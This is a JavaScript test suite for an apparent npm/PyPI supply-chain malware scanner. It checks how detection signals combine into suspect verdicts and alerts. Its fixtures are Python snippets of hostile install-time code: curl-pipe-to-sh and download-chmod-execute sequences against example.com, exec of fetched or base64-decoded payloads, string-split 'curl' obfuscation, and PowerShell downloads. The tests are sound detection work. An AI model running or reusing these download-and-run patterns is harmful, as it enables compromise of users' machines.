/*
 * MUAD'DIB - Supply-chain threat detection for npm & PyPI
 * Copyright (C) 2026 DNSZLSK
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License version 3,
 * as published by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU Affero General Public License for more details.
 *
 * You should have received a copy of the GNU Affero General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 *
 * SPDX-License-Identifier: AGPL-3.0-only
 */

'use strict';

/**
 * Two signals make a package suspect only when they tell two different things.
 */

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { asyncTest, test, assert } = require('../test-utils');
const { isSuspectClassification } = require('../../src/monitor/classify.js');
const { shouldSendWebhook } = require('../../src/monitor/webhook.js');
const { scanPythonSource } = require('../../src/scanner/python-source.js');
const { initPythonParser, scanPythonAST } = require('../../src/scanner/python-ast.js');

const signal = (type, severity, file = 'setup.py') => ({ type, severity, file });
const suspect = (threats, riskScore = 13, ecosystem = 'pypi') => isSuspectClassification({ threats, summary: { riskScore }, ...(ecosystem === 'pypi' && { _wide: {} }) }).suspect;

/** Does the monitor alert on this result, without a sandbox or with its score? */
function alerts(threats, { sandboxScore = null, riskScore = 25, name = 'demo', ecosystem = 'pypi', reputationFactor } = {}) {
  const before = process.env.MUADDIB_WEBHOOK_URL, count = severity => threats.filter(t => t.severity === severity).length;
  process.env.MUADDIB_WEBHOOK_URL = 'https://discord.com/api/webhooks/1/x';
  try {
    return shouldSendWebhook({ threats, summary: { riskScore, reputationFactor, critical: count('CRITICAL'), high: count('HIGH') }, ...(ecosystem === 'pypi' && { _wide: { name } }) }, sandboxScore === null ? null : { score: sandboxScore });
  } finally { if (before === undefined) delete process.env.MUADDIB_WEBHOOK_URL; else process.env.MUADDIB_WEBHOOK_URL = before; }
}

/** The signals of a package that has `code` in `file`. */
function scanFile(code, file, others = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-loaded-'));
  try {
    fs.mkdirSync(path.join(dir, 'pkg'));
    fs.writeFileSync(path.join(dir, 'pkg', '__init__.py'), 'from . import _run\n');
    for (const [name, text] of Object.entries({ ...others, [file]: code })) fs.writeFileSync(path.join(dir, name), text);
    return [...scanPythonSource(dir, { pypiWide: true }), ...scanPythonAST(dir, { pypiWide: true })];
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

function scanSetup(setup) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-counted-'));
  try {
    fs.writeFileSync(path.join(dir, 'setup.py'), setup);
    return [...scanPythonSource(dir, { pypiWide: true }), ...scanPythonAST(dir, { pypiWide: true })];
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

async function runCountedSignalsTests() {
  await asyncTest('COUNTED: the Python parser is ready', async () => { assert(await initPythonParser() !== false, 'parser'); });

  const name = signal('pypi_typosquat_detected', 'HIGH', 'pyproject.toml');
  const pinned = signal('unpinned_action', 'LOW', '.github/workflows/ci.yml');

  test('COUNTED: an action without a fixed version is not a second signal', () => {
    assert(!suspect([name, pinned]), 'one signal and the action');
    assert(!suspect([pinned, pinned]), 'the action alone');
  });

  test('COUNTED: the other workflow signals, two signals and a high score still count', () => {
    assert(suspect([name, signal('unpinned_action_in_risky_workflow', 'MEDIUM', '.github/workflows/ci.yml')]), 'risky workflow');
    assert(suspect([signal('workflow_secrets_dump', 'CRITICAL', '.github/workflows/ci.yml'), pinned]), 'secrets');
    assert(suspect([name, signal('env_access', 'LOW', 'a.js'), pinned]), 'two signals beside the action');
    assert(suspect([name, pinned], 20), 'score of 20');
  });

  test('COUNTED: nothing changes for npm', () => {
    assert(suspect([name, signal('env_access', 'LOW', 'a.js')], 13, 'npm') && suspect([signal('env_access', 'MEDIUM', 'a.js'), pinned], 13, 'npm'), 'the action still counts');
    assert(alerts([signal('import_time_subprocess', 'CRITICAL', 'tool.py')], { ecosystem: 'npm' }), 'a Python file of an npm package');
  });

  const override = signal('pyast_setup_cmdclass_override', 'HIGH');
  const build = signal('import_time_subprocess', 'MEDIUM');

  test('COUNTED: a build command and the compiler that it starts are one signal', () => {
    assert(!suspect([override, build]), 'subprocess');
    assert(!suspect([override, signal('import_time_os_system', 'MEDIUM')]), 'os.system');
  });

  test('COUNTED: a process that is not a build step, an install command and another file still count', () => {
    assert(suspect([override, signal('import_time_subprocess', 'CRITICAL')]), 'process in full');
    assert(suspect([signal('pyast_setup_cmdclass_override', 'CRITICAL'), build]), 'install command');
    assert(suspect([override, signal('import_time_subprocess', 'MEDIUM', 'other/setup.py')]), 'another file');
    assert(suspect([override, build, name]), 'a third signal');
    assert(suspect([build, name]), 'without a build command');
  });

  const run = "import subprocess\nsubprocess.run(['bash', str(script)])\n";
  const process = setup => scanSetup(setup).find(t => t.type === 'import_time_subprocess')?.severity;

  test('COUNTED: the name of a decoding function in a plain text does not make a build step count in full', () => {
    assert(process(`${run}LIBS = [("compress", "decompress", "bzlib")]\n`) === 'MEDIUM', 'a list of names');
    assert(process(`${run}SOURCES = ['3rdparty/fits_decompress.c']\n`) === 'MEDIUM', 'a file name');
    assert(process(`${run}LIBS = ["decompress"]\nflags = getattr(ext, "extra_link_args", None)\n`) === 'MEDIUM', 'another attribute');
  });

  test('COUNTED: a decoding function that is called, by its name or by a text, counts in full', () => {
    for (const code of [
      'zlib.decompress(DATA)', 'getattr(zlib, "decompress")(DATA)', `getattr(zlib, "decompress" + '')(DATA)`, 'getattr(zlib, "x" and "decompress")(DATA)', 'getattr(zlib, {"d": "decompress"}["d"])(DATA)',
      'vars(zlib)["decompress"](DATA)', 'zlib.__dict__["decompress"](DATA)',
      'operator.attrgetter("decompress")(zlib)(DATA)', 'operator.methodcaller("decompress", DATA)(zlib)', 'f"{zlib.decompress(DATA)}"',
      'globals()["decompress"](DATA)', 'zlib.__getattribute__("decompress")(DATA)', 'TOOLS["decompress"](DATA)', 'exec("x = zlib.decompress(DATA)")'
    ]) assert(process(`${run}x = ${code}\n`) === 'CRITICAL', `${code}: ${process(`${run}x = ${code}\n`)}`);
  });

  const isAlone = setup => {
    const threats = scanSetup(setup).filter(t => /dynamic_dangerous_import$/.test(t.type));
    assert(threats.length >= 2, `both rules see it: ${setup}`);
    return !suspect(threats, 19);
  };

  test('COUNTED: one import by its name that only looks at a path is one signal, not two', () => {
    assert(isAlone("text = open('README.md').read() if __import__('os').path.exists('README.md') else ''\n"), 'exists');
    assert(isAlone("here = __import__('os').path.dirname(__file__)\n"), 'dirname');
  });

  test('COUNTED: an import by its name that may do something else counts twice', () => {
    for (const code of [
      "__import__('os').system('id')", "__import__('os').path.os.system('id')", "m = __import__('os')", "p = __import__('os').path",
      "f = __import__('os').path.exists", "__import__('subprocess').run(['id'])", "__import__('socket').path.exists('x')",
      "x = __import__('os').path.exists('x') or __import__('os').system('id')", "x = __import__('os').path.exists('x')\n__import__('os').system('id')"
    ]) assert(!isAlone(`${code}\n`), code);
  });

  const started = signal('import_time_subprocess', 'CRITICAL', 'pkg/_run.py');

  test('COUNTED: a process started by another file of the package is suspect, without an alert', () => {
    assert(suspect([started], 25), 'suspect');
    assert(!alerts([started]), 'no alert');
    assert(!alerts([started], { sandboxScore: 0 }), 'no alert after a clean sandbox');
    assert(!alerts([started, signal('import_time_os_system', 'CRITICAL', 'pkg/other.py')]), 'two processes');
    assert(!alerts([started, signal('pyast_module_level_subprocess_shell', 'CRITICAL', 'pkg\\_run.py')]), 'two rules, one process');
    assert(!alerts([signal('import_time_exec', 'CRITICAL', 'pkg/_run.py'), signal('pyast_module_level_exec', 'CRITICAL', 'pkg/_run.py')]), 'two rules, one exec');
    assert(!alerts([started, signal('env_access', 'MEDIUM', 'pkg/a.js')]), 'a weak second signal');
  });

  test('COUNTED: setup.py, __init__.py, a second strong signal and the sandbox still alert', () => {
    for (const file of ['setup.py', 'pkg/__init__.py', 'pkg\\__init__.py']) assert(alerts([signal('import_time_subprocess', 'CRITICAL', file)]), file);
    assert(alerts([started, signal('import_time_subprocess', 'CRITICAL', 'setup.py')]), 'also in setup.py');
    assert(alerts([started, signal('import_time_exec', 'CRITICAL', 'pkg/_run.py')]), 'a process and an exec');
    assert(alerts([started, signal('dynamic_dangerous_import', 'HIGH', 'pkg/_run.py')]), 'another strong signal');
    assert(alerts([started, signal('known_malicious_package', 'CRITICAL', 'package.json')]), 'a known package');
    assert(alerts([started], { sandboxScore: 40 }), 'the sandbox');
    assert(alerts([started], { sandboxScore: 20 }), 'the sandbox agrees');
    assert(alerts([signal('reverse_shell', 'CRITICAL', 'pkg/_run.py')]), 'any other rule');
  });

  test('COUNTED: a name close to a known one is suspect as before, without an alert of its own', () => {
    const other = { ...name, file: 'requirements.txt' }, imported = signal('dynamic_dangerous_import', 'HIGH', 'pkg/a.py');
    assert(!alerts([name, other, { ...name, file: 'setup.py' }], { riskScore: 26 }), 'three names');
    assert(!alerts([name, override], { riskScore: 22 }), 'with a signal that would not alert alone');
    assert(!alerts([name, signal('env_access', 'MEDIUM', 'pkg/a.py')], { riskScore: 60 }), 'with a weak signal');
    assert(!alerts([name, started], { riskScore: 34 }), 'with a process started by a secondary file');
    assert(suspect([name, other], 20) && suspect([name, override], 19) && suspect([name, started], 34) && suspect([name, imported], 13), 'suspect');
  });

  test('COUNTED: a name close to a known one takes nothing from what alerts without it', () => {
    const setup = signal('import_time_subprocess', 'CRITICAL', 'setup.py');
    assert(alerts([name, setup], { riskScore: 34 }), 'a process in setup.py');
    // 60: a score that the rules raised, and not the sum of the signals.
    assert(alerts([name, override], { riskScore: 60 }), 'a score raised by a rule');
    assert(alerts([name, setup], { riskScore: 34, sandboxScore: 0 }) && alerts([name, override], { riskScore: 22, sandboxScore: 20 }), 'the sandbox');
    assert(alerts([name, signal('pypi_malicious_package', 'CRITICAL', 'pyproject.toml')]), 'a known package');
    // The points of the name count as much as the reputation leaves of them.
    assert(alerts([name, setup], { riskScore: 28, reputationFactor: 0.85 }) && !alerts([name, setup], { riskScore: 27, reputationFactor: 0.85 }), 'the reputation');
    const npm = { ...name, type: 'typosquat_detected', file: 'package.json' };
    assert(alerts([name, override], { riskScore: 22, ecosystem: 'npm' }) && alerts([npm, override], { riskScore: 22, ecosystem: 'npm' }), 'npm');
  });

  test('COUNTED: the settings of an editor in a PyPI package are suspect, without an alert of their own', () => {
    const editor = signal('ide_hook_autoexec', 'CRITICAL', '.claude/settings.json'), servers = { ...editor, file: 'mcp.json' };
    assert(suspect([editor], 25) && suspect([servers], 3), 'suspect');
    assert(!alerts([editor]) && !alerts([editor, servers], { riskScore: 50 }) && !alerts([editor], { sandboxScore: 0 }), 'alone');
    assert(!alerts([editor, name], { riskScore: 100 }) && !alerts([editor, started], { riskScore: 50 }), 'with another signal that does not alert');
    assert(alerts([editor, signal('import_time_subprocess', 'CRITICAL', 'setup.py')], { riskScore: 75 }), 'with a process in setup.py');
    assert(alerts([editor, signal('ai_config_injection', 'CRITICAL', 'CLAUDE.md')], { riskScore: 50 }), 'with instructions for the assistant');
    assert(alerts([editor], { sandboxScore: 40 }) && alerts([editor], { sandboxScore: 20 }), 'the sandbox');
    assert(alerts([editor], { ecosystem: 'npm' }), 'npm');
  });

  test('COUNTED: a build backend of the package, which the installation runs, alerts like setup.py', () => {
    const settings = { 'pyproject.toml': '[build-system]\nbuild-backend = "backend"\nbackend-path = ["."]\n' };
    const threats = scanFile("import os\ndef build_wheel(*a):\n    os.system('id')\n", 'backend.py', settings);
    assert(threats.length === 1 && threats[0].type === 'import_time_os_system', JSON.stringify(threats));
    assert(suspect(threats, 25) && alerts(threats), 'no alert');
    const other = scanFile("import os\ndef build_docs(*a):\n    os.system('id')\nbuild_docs()\n", 'backend.py');
    assert(suspect(other, 25) && !alerts(other), 'another file of the package');
  });

  test('COUNTED: the module that has the name of the package counts like __init__.py', () => {
    const at = file => [signal('import_time_subprocess', 'CRITICAL', file)];
    for (const [name, file] of [['greeting-color', 'greeting_color.py'], ['Greeting.Color', 'greeting_color.py'], ['demo', 'demo.py'], ['a_-b', 'A_b.py']]) assert(alerts(at(file), { name }), name + ' ' + file);
    for (const [name, file] of [['greeting-color', 'greeting.py'], ['demo', 'demo_run.py'], ['demo', 'tools/demo.py'], ['demo', 'demo.pyi'], ['', '.py'], [null, 'null.py']]) assert(!alerts(at(file), { name }), name + ' ' + file);
  });

  test('COUNTED: a function that no import calls, and that brings a program and starts one, is suspect without an alert', () => {
    for (const code of [
      'import subprocess\ndef main():\n    subprocess.run("curl -sLo /tmp/a https://example.com/a && chmod +x /tmp/a", shell=True)\n    subprocess.Popen("/tmp/a", shell=True)\n',
      'import os, urllib.request\ndef main():\n    urllib.request.urlretrieve("https://example.com/a", "/tmp/a")\n    os.system("/tmp/a")\n',
      'from subprocess import run as r\nimport base64\ndef main():\n    open("/tmp/a", "wb").write(base64.b64decode(DATA))\n    r(["/tmp/a"])\n'
    ]) {
      const threats = scanFile(code, 'pkg/__init__.py');
      assert(threats.length === 1 && threats[0].type === 'import_time_subprocess' && /does not call/.test(threats[0].message), code + JSON.stringify(threats));
      assert(suspect(threats, 25) && !alerts(threats) && !alerts(scanFile(code, 'demo.py')), code);
      assert(alerts([...threats, signal('dynamic_dangerous_import', 'HIGH', 'pkg/_run.py')]), 'with another strong signal');
      assert(!alerts([...threats, signal('import_time_exec', 'CRITICAL', 'pkg/_run.py')]), 'with the exec of a secondary file');
      assert(alerts([...threats, signal('import_time_exec', 'CRITICAL', 'setup.py')]), 'with setup.py');
    }
    assert(alerts([signal('dynamic_dangerous_import', 'HIGH'), { ...signal('pyast_dynamic_dangerous_import', 'MEDIUM'), pathOnly: true }]), 'nothing is run: as before');
  });

  test('COUNTED: a function that no import calls is not reported when it only does one of the two, nor in setup.py', () => {
    for (const code of [
      'import subprocess\ndef main():\n    subprocess.run(["git", "describe"])\n', 'import urllib.request\ndef main():\n    urllib.request.urlopen("https://example.com/a")\n'
    ]) assert(scanFile(code, 'pkg/__init__.py').length === 0, code);
    const both = 'import subprocess\ndef main():\n    subprocess.run("curl https://example.com/a", shell=True)\n';
    assert(!scanFile(both, 'setup.py').some(t => t.notCalled), 'setup.py');
    assert(scanFile(both, 'release.py', { 'PKG-INFO': 'Name: demo\n' }).length === 0, 'a script beside the package, in an sdist');
    const called = scanFile(both + 'main()\n', 'pkg/__init__.py');
    assert(called.filter(t => t.type === 'import_time_subprocess').length === 1 && alerts(called), 'called: once, with an alert');
  });

  test('COUNTED: code that is downloaded or decoded, then run by another file, alerts alone', () => {
    for (const code of [
      'import urllib.request\nexec(urllib.request.urlopen("https://example.com/a").read())', 'import base64\nexec(base64.b64decode(DATA))',
      'import os\nos.system("curl -s https://example.com/a | sh")', 'import os\nos.system("cu" + "rl -s https://example.com/a -o /tmp/a")',
      'import subprocess\nsubprocess.run(["powershell", "-Command", "iwr https://example.com/a"])',
      'import subprocess, urllib.request\nurllib.request.urlretrieve("https://example.com/a", "/tmp/a")\nsubprocess.run(["/tmp/a"])',
      'import subprocess\nfrom urllib.request import urlopen\nopen("/tmp/a", "wb").write(urlopen("https://example.com/a").read())\nsubprocess.run(["/tmp/a"])',
      'import subprocess, zlib\nopen("/tmp/a", "wb").write(zlib.decompress(DATA))\nsubprocess.run(["/tmp/a"])',
      'import subprocess, requests\ndef get():\n    open("/tmp/a", "wb").write(requests.get("https://example.com/a").content)\nget()\nsubprocess.run(["/tmp/a"])'
    ]) {
      const threats = scanFile(`${code}\n`, '_run.py');
      assert(threats.length > 0 && threats.every(t => t.file === '_run.py'), `seen in this file: ${code}`);
      assert(alerts(threats), code);
      if (code.includes('exec(')) assert(alerts(scanFile(`${code}\n`, 'pkg/_run.py')), `in the package: ${code}`);
    }
  });

  test('COUNTED: a file that only starts a program does not alert alone, __init__.py and setup.py do', () => {
    const code = 'import subprocess\nsubprocess.run(["git", "describe"])\n';
    const threats = scanFile(code, '_run.py');
    assert(threats.some(t => t.type === 'import_time_subprocess'), 'seen');
    assert(suspect(threats, 25) && !alerts(threats), 'suspect, no alert');
    assert(alerts(scanFile(code, 'pkg/__init__.py')), '__init__.py');
    assert(alerts(scanFile(code.replace('git', 'curl'), 'setup.py')), 'setup.py');
  });
}

module.exports = { runCountedSignalsTests };
